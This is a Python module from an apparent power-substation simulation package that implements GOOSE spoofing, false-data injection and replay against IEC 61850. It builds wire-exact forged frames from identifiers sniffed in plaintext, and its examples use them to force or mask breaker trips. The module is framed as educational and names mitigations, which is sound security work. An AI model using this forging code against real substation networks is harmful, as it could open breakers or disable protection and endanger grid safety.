"""GOOSE spoofing / false-data injection — a substation-LAN attacker.

This module models the best-known cyber-security weakness of IEC 61850 GOOSE: in its base form
(IEC 61850-8-1) GOOSE has **no authentication and no encryption**. Frames are plaintext layer-2
multicast, and a subscriber trusts any frame whose ``gocbRef`` / ``APPID`` / dataset match what it
was configured to expect. There is nothing in the protocol a subscriber can use to tell a genuine
publisher from a counterfeit one.

An attacker who gains access to the substation (process/station bus) LAN can therefore:

1. **Reconnaissance** — passively sniff one legitimate frame and read, in clear, every identifier
   needed to impersonate the publisher (`GooseAttacker.from_frame`). No keys, no handshake.
2. **False-data injection** — forge frames carrying attacker-chosen values with a ``stNum`` above
   the genuine one, so subscribers accept them as a fresh, real state change
   (`GooseAttacker.forge`). A forged ``Trip = True`` opens a breaker that should stay closed; a
   forged ``Trip = False`` held at a high ``stNum`` masks a genuine trip so protection cannot act.
3. **Replay** — re-emit a captured frame verbatim (`GooseAttacker.replay`).

Everything works on ``bytes``, so an attack frame is bit-for-bit what a NIC would put on the wire —
the same frame the real device would send, which is precisely the point: the subscriber cannot
distinguish them. This is a defensive/educational simulation; mitigations (IEC 62351-6 signed
GOOSE, ``stNum`` sanity checks, VLAN/segmentation, GOOSE-aware IDS) are discussed in the tests.

Example:
    A protection relay publishes "no trip". An attacker sniffs that one frame, forges a counterfeit
    "trip" with a higher ``stNum``, and a subscriber accepts the attacker's value as genuine:

    ```{python}
    from pac_sim.protocols.iec61850 import (
        GooseAttacker, GoosePublisher, GooseSubscriber, GooseValue,
    )

    relay = GoosePublisher("RELAYLD/LLN0$GO$gcbTrip", "RELAYLD/LLN0$TripDs", "RelayTrip",
                           appid=0x1001)
    genuine = relay.publish([GooseValue.boolean(False)], timestamp=1_700_000_000.0)
    # 1. Recon: one sniffed plaintext frame reveals every identifier.
    attacker = GooseAttacker.from_frame(genuine)
    print(attacker.gocb_ref)
    # 2. Inject a forged TRIP with stNum above the genuine one (sniffed stNum was 1).
    forged = attacker.forge([GooseValue.boolean(True)], st_num=2, timestamp=1_700_000_000.5)
    # 3. A breaker subscriber cannot tell the forgery from the real relay.
    sub = GooseSubscriber(appid=0x1001, gocb_ref="RELAYLD/LLN0$GO$gcbTrip")
    _ = sub.receive(genuine)         # genuine state: stNum=1, trip=False
    reception = sub.receive(forged)  # the attacker's frame
    print(reception.state_changed)          # accepted as a fresh state change …
    print(reception.message.data[0].value)  # … and the breaker now believes: TRIP
    ```
"""

from __future__ import annotations

import time
from collections.abc import Sequence

from pac_sim.protocols.iec61850.goose import (
    DEFAULT_APPID,
    DEFAULT_DESTINATION,
    DEFAULT_SOURCE,
    GooseFrame,
    GooseMessage,
    GooseValue,
    decode_goose_pdu,
    encode_goose_pdu,
)


class GooseAttacker:
    """Forge GOOSE frames impersonating a victim publisher.

    Construct one directly from identifiers, or — modelling reconnaissance — learn them from a
    single sniffed frame with `GooseAttacker.from_frame`. Every field an attacker needs travels in
    clear in a normal GOOSE frame, so ``from_frame`` is all the setup a real attacker requires.

    Example:
        ```{python}
        from pac_sim.protocols.iec61850 import GoosePublisher, GooseValue
        from pac_sim.protocols.iec61850.attacks import GooseAttacker

        # one sniffed frame is all the setup a real attacker needs
        victim = GoosePublisher("LD/LLN0$GO$gcb", "LD/LLN0$DS", "GID", appid=0x1001)
        sniffed = victim.publish([GooseValue.boolean(False)], timestamp=0.0)
        attacker = GooseAttacker.from_frame(sniffed)
        print(attacker.appid == 0x1001)  # recon recovered the victim's APPID from cleartext
        forged = attacker.forge([GooseValue.boolean(True)], st_num=99)
        print(len(forged) > 0)           # a counterfeit "trip" frame, indistinguishable on the wire
        ```
    """

    def __init__(
        self,
        gocb_ref: str,
        dataset_ref: str,
        go_id: str,
        *,
        appid: int = DEFAULT_APPID,
        conf_rev: int = 1,
        destination: bytes = DEFAULT_DESTINATION,
        source: bytes = DEFAULT_SOURCE,
        vlan_id: int | None = None,
        time_allowed_to_live: int = 2000,
    ) -> None:
        self.gocb_ref = gocb_ref
        self.dataset_ref = dataset_ref
        self.go_id = go_id
        self.appid = appid
        self.conf_rev = conf_rev
        self.destination = destination
        self.source = source
        self.vlan_id = vlan_id
        self.time_allowed_to_live = time_allowed_to_live

    @classmethod
    def from_frame(cls, frame: bytes, *, impersonate_source: bool = True) -> GooseAttacker:
        """Build an attacker from one sniffed frame (reconnaissance).

        Reads the victim's ``gocbRef``, ``datSet``, ``goID``, ``APPID``, ``confRev``, destination
        multicast MAC and VLAN straight out of the plaintext frame — everything needed to
        counterfeit it. With ``impersonate_source`` (the default) the attacker also spoofs the
        victim's source MAC, so the forgery is indistinguishable at layer 2; set it False to keep
        the attacker's own MAC (what a naive injection tool would do, and what MAC-based detection
        could catch).

        Example:
            ```{python}
            from pac_sim.protocols.iec61850 import GoosePublisher, GooseValue
            from pac_sim.protocols.iec61850.attacks import GooseAttacker

            victim = GoosePublisher("LD/LLN0$GO$gcb", "LD/LLN0$DS", "GID", appid=0x1001)
            sniffed = victim.publish([GooseValue.boolean(False)], timestamp=0.0)
            attacker = GooseAttacker.from_frame(sniffed)
            print((attacker.gocb_ref, attacker.appid))  # recovered from the cleartext frame
            ```

        Raises:
            GooseDecodeError: if ``frame`` is not a decodable GOOSE frame.
        """
        parsed = GooseFrame.decode(frame)
        message = decode_goose_pdu(parsed.apdu)
        return cls(
            message.gocb_ref,
            message.dataset_ref,
            message.go_id,
            appid=parsed.appid,
            conf_rev=message.conf_rev,
            destination=parsed.destination,
            source=parsed.source if impersonate_source else DEFAULT_SOURCE,
            vlan_id=parsed.vlan_id,
            time_allowed_to_live=message.time_allowed_to_live,
        )

    def forge(
        self,
        data: Sequence[GooseValue],
        *,
        st_num: int,
        sq_num: int = 0,
        timestamp: float | None = None,
        test: bool = False,
    ) -> bytes:
        """Encode a counterfeit frame carrying attacker-chosen ``data``.

        To be accepted as a fresh state change rather than an old retransmission, ``st_num`` must
        exceed the ``stNum`` the subscriber last saw from the genuine publisher (which the attacker
        reads from sniffed frames). The returned bytes are exactly what the real device would put on
        the wire for those values — a subscriber has no protocol-level way to reject them.

        Example:
            ```{python}
            from pac_sim.protocols.iec61850 import GoosePublisher, GooseSubscriber, GooseValue
            from pac_sim.protocols.iec61850.attacks import GooseAttacker

            victim = GoosePublisher("LD/LLN0$GO$gcb", "LD/LLN0$DS", "GID", appid=0x1001)
            attacker = GooseAttacker.from_frame(victim.publish([GooseValue.boolean(False)]))
            forged = attacker.forge([GooseValue.boolean(True)], st_num=99)
            reception = GooseSubscriber(appid=0x1001).receive(forged)
            print(reception.message.data[0].value)  # a counterfeit TRIP the subscriber trusts
            ```
        """
        message = GooseMessage(
            gocb_ref=self.gocb_ref,
            dataset_ref=self.dataset_ref,
            go_id=self.go_id,
            conf_rev=self.conf_rev,
            st_num=st_num,
            sq_num=sq_num,
            timestamp=time.time() if timestamp is None else timestamp,
            data=list(data),
            time_allowed_to_live=self.time_allowed_to_live,
            test=test,
        )
        frame = GooseFrame(
            apdu=encode_goose_pdu(message),
            destination=self.destination,
            source=self.source,
            appid=self.appid,
            vlan_id=self.vlan_id,
        )
        return frame.encode()

    @staticmethod
    def replay(frame: bytes) -> bytes:
        """Re-emit a previously captured frame verbatim (replay attack).

        No decoding or re-encoding: the exact captured bytes go back on the wire. Whether a replay
        has any effect depends on the subscriber's ``stNum`` tracking — a stale ``stNum`` is ignored
        by a subscriber that has already moved on, which is why injection (`forge`, with a bumped
        ``stNum``) is the more potent technique.

        Example:
            ```{python}
            from pac_sim.protocols.iec61850 import GoosePublisher, GooseValue
            from pac_sim.protocols.iec61850.attacks import GooseAttacker

            captured = GoosePublisher("LD/LLN0$GO$gcb", "LD/LLN0$DS", "GID").publish(
                [GooseValue.boolean(True)], timestamp=0.0
            )
            print(GooseAttacker.replay(captured) == captured)  # the exact bytes go back out
            ```
        """
        return bytes(frame)
